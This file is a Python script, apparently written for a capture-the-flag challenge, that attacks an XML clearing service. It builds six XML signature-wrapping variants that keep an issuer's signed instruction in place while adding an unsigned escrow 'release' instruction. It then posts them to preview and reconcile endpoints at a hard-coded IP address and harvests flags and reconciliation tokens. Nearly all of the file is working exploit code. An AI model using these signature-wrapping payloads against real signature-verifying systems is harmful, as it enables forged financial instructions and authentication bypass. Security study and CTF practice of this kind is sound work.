#!/usr/bin/env python3
"""Meridian CTF stage 10: bounded XMLDSig container + document-order diagnostics.

Uses a fresh issuer-signed XML, preserves its SignedInfo, SignatureValue and signed
Instruction exactly, and compares previously untested standard XMLDSig containers
and element-order arrangements. No COMMIT and no receipt mutations.

For permitted CTF environment only. Python standard library, Windows-friendly.
"""

import argparse
import datetime as dt
import hashlib
import json
import re
import sys
import time
import urllib.error
import urllib.request
import zipfile
from pathlib import Path
import xml.etree.ElementTree as ET

BASE_DOC = '/api/documents/CLR-2610-071.xml'
RECON = '/api/imports/reconcile'
PREVIEW = '/api/imports/preview'
SIGNED_RE = re.compile(rb'<m:Instruction\s+Id="INST-071-A">.*?</m:Instruction>', re.S)
FLAG_RE = re.compile(r'CTF365\{[^}\r\n]{1,400}\}', re.I)
DTD_ENTITY = b'&footer;'
MNS = 'urn:meridian:clearing:2024'
DSNS = 'http://www.w3.org/2000/09/xmldsig#'


def make_variants(source: bytes):
    m = SIGNED_RE.search(source)
    if not m:
        raise ValueError('Signed instruction INST-071-A not found')
    signed = m.group(0)
    operations = b'<m:Operations>' + signed + b'</m:Operations>'
    if source.count(operations) != 1:
        raise ValueError('Unexpected original Operations layout')
    if b'<ds:SignatureValue>' not in source or b'</ds:Signature>' not in source:
        raise ValueError('Unexpected Signature layout')
    if source.count(b'<m:Extensions/>') != 1:
        raise ValueError('Unexpected Extensions layout')

    active = (b'<m:Instruction Id="INST-071-POST">'
              b'<m:Batch>CLR-2610-071</m:Batch>'
              b'<m:Account>ESCROW-AUDIT-71</m:Account>'
              b'<m:Operation>release</m:Operation>'
              b'<m:Amount>0.00</m:Amount>'
              b'<m:Currency>PLN</m:Currency>'
              b'</m:Instruction>')
    replaced = source.replace(operations, b'<m:Operations>' + active + b'</m:Operations>', 1)
    variants = {
        'original_control': source,
        # XMLDSig explicitly defines ds:Object for carrying data within a signature.
        'signed_in_ds_object': replaced.replace(
            b'</ds:Signature>',
            b'<ds:Object Id="HIST-071">' + signed + b'</ds:Object></ds:Signature>', 1),
        # XMLDSig standard SignatureProperty/SignatureProperties inside ds:Object.
        'signed_in_ds_signature_property': replaced.replace(
            b'</ds:Signature>',
            (b'<ds:Object Id="HIST-071"><ds:SignatureProperties>'
             b'<ds:SignatureProperty Target="#INST-071-A">' + signed +
             b'</ds:SignatureProperty></ds:SignatureProperties></ds:Object>'
             b'</ds:Signature>'), 1),
        # Control: compare with an XMLDSig Object as a Header sibling.
        'ds_object_header_sibling': replaced.replace(
            b'</m:Header>', b'<ds:Object Id="HIST-071">' + signed +
            b'</ds:Object></m:Header>', 1),
        # Test document-order differences: signed record before current posting.
        'archive_before_operations': replaced.replace(
            b'<m:Operations>', b'<m:Archive>' + signed + b'</m:Archive><m:Operations>', 1),
        # Keep signed posting active but place an unsigned nested record before it.
        'unsigned_before_signed_operations': source.replace(
            b'<m:Operations>', b'<m:Extensions>' + active + b'</m:Extensions><m:Operations>', 1
        ).replace(b'<m:Extensions/>', b'', 1),
        # Two sibling Operations blocks, each with a single instruction.
        'two_root_operations': source.replace(
            b'</m:Operations>', b'</m:Operations><m:Operations>' + active +
            b'</m:Operations>', 1),
    }
    for key, payload in variants.items():
        if payload.count(signed) != 1:
            raise AssertionError(f'{key}: signed instruction mutated/duplicated')
        if payload.count(b'<ds:SignedInfo>') != 1:
            raise AssertionError(f'{key}: SignedInfo mutated/duplicated')
        if payload.count(b'<ds:SignatureValue>') != 1:
            raise AssertionError(f'{key}: signature container mutated/duplicated')
        if payload.count(signed) != 1:
            raise AssertionError(f'{key}: signed instruction missing')
        # Locally replace the known external entity so stdlib can parse syntactically.
        sanitized = payload.replace(DTD_ENTITY, b'Meridian footer')
        root = ET.fromstring(sanitized)
        if root.tag != f'{{{MNS}}}ClearingEnvelope':
            raise AssertionError(f'{key}: root changed')
        ids = [node for node in root.iter(f'{{{MNS}}}Instruction')
               if node.get('Id') == 'INST-071-A']
        refs = list(root.iter(f'{{{DSNS}}}Reference'))
        if len(ids) != 1 or len(refs) != 1 or refs[0].get('URI') != '#INST-071-A':
            raise AssertionError(f'{key}: signature reference changed or ambiguous')
    return variants


class Client:
    def __init__(self, base: str, delay: float, timeout: float):
        self.base, self.delay, self.timeout = base.rstrip('/'), delay, timeout
        self.last = 0.0
        self.trace = []
        self.payloads = {}
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))

    def send(self, label: str, method: str, path: str, payload=None):
        pause = self.delay - (time.monotonic() - self.last)
        if pause > 0:
            time.sleep(pause)
        headers = {'User-Agent': 'Meridian-Stage10-XMLDSig-CTF/1.0',
                   'Accept': 'application/json, application/xml, text/plain, */*'}
        if payload is not None:
            headers['Content-Type'] = 'application/xml'
            self.payloads[label] = payload
        req = urllib.request.Request(self.base+path, data=payload, method=method, headers=headers)
        for attempt in range(2):
            self.last = time.monotonic()
            try:
                with self.opener.open(req, timeout=self.timeout) as resp:
                    status, raw = resp.status, resp.read(350_000)
            except urllib.error.HTTPError as ex:
                status, raw = ex.code, ex.read(350_000)
            except Exception as ex:
                status, raw = -1, f'{type(ex).__name__}: {ex}'.encode()
            if status != 429 or attempt == 1:
                break
            print('[429] Throttled; pausing before retry')
            time.sleep(8)
        body = raw.decode('utf-8', 'replace')
        try: result = json.loads(body)
        except (ValueError,TypeError): result = {}
        event = {'name': label, 'method': method, 'path': path,
                 'status': status, 'response': body,
                 'timestamp': dt.datetime.now(dt.timezone.utc).isoformat()}
        self.trace.append(event)
        explanation = result.get('detail') or result.get('error') or ''
        if label.startswith('preview_'):
            instruction = result.get('instruction') or {}
            explanation = f"instruction={instruction.get('Account')} / {instruction.get('Operation')} | {explanation}"
        print(f'[{status:>3}] {label:42} {explanation[:130]}')
        matches = FLAG_RE.findall(body)
        if matches:
            print('SERVER FLAGS:', matches)
        return status, result

    def save(self, output):
        summaries=[]
        for e in self.trace:
            try: obj=json.loads(e['response'])
            except ValueError: obj={}
            if not isinstance(obj,dict): obj={}
            summaries.append(f"{e['status']:>3} {e['name']:<45} " +
                             str(obj.get('detail',obj.get('instruction','')))[:140])
        with zipfile.ZipFile(output, 'w', compression=zipfile.ZIP_DEFLATED) as z:
            z.writestr('trace.json', json.dumps(self.trace,ensure_ascii=False,indent=2))
            z.writestr('summary.txt','\n'.join(summaries)+'\n')
            for k,v in self.payloads.items():z.writestr('payloads/'+k+'.xml',v)
        print('\nSaved:', Path(output).resolve())


def main():
    ap=argparse.ArgumentParser(description='Meridian Stage 10: six XMLDSig/ordering differential probes; NO COMMIT')
    ap.add_argument('host', nargs='?', default='89.108.127.99')
    ap.add_argument('port', nargs='?', type=int, default=8097)
    ap.add_argument('--delay',type=float,default=2.2)
    ap.add_argument('--timeout',type=float,default=16)
    ap.add_argument('--output',default='meridian_stage10_dump.zip')
    ap.add_argument('--preview-only',action='store_true',help='No reconcile requests')
    ap.add_argument('--fixture',help='Offline test from a stored XML; makes ZIP without network requests')
    args=ap.parse_args()
    if not re.fullmatch(r'[A-Za-z0-9.-]+',args.host) or not 1<=args.port<=65535:
        ap.error('Invalid host/port')
    if not 0<=args.delay<=20 or not 1<=args.timeout<=60:
        ap.error('Invalid delay/timeout')
    c=Client(f'http://{args.host}:{args.port}',args.delay,args.timeout)
    if args.fixture:
        source=Path(args.fixture).read_bytes()
    else:
        code,response=c.send('get_fresh_signed_xml','GET',BASE_DOC)
        if code!=200 or not isinstance(response,dict):
            # GET is XML, not JSON: read the actual saved trace response instead.
            if code!=200:
                c.save(args.output)
                return
        source=c.trace[-1]['response'].encode('utf-8')
    variants=make_variants(source)
    ref_digest = hashlib.sha256(SIGNED_RE.search(source).group(0)).hexdigest()
    print('Signed instruction bytes SHA-256:',ref_digest)
    print('Valid locally:',len(variants),'XML variants (1 original + 6 new)')
    if args.fixture:
        c.payloads=variants
        c.save(args.output)
        return
    for label,payload in variants.items():
        # Small mutation-free preview to identify selection semantics.
        if label != 'original_control':
            c.send('preview_'+label,'POST',PREVIEW,payload)
        if not args.preview_only:
            status,obj=c.send('reconcile_'+label,'POST',RECON,payload)
            if obj.get('reconciliation_token'):
                print('*** Reconciliation token returned for', label,
                      '(stored in trace; NO COMMIT will be sent).')
    c.save(args.output)

if __name__ == '__main__':
    try: main()
    except (ValueError,AssertionError,ET.ParseError) as e:
        print('Stopped safely:',str(e))
        sys.exit(2)
    except KeyboardInterrupt:
        print('Interrupted')
        sys.exit(130)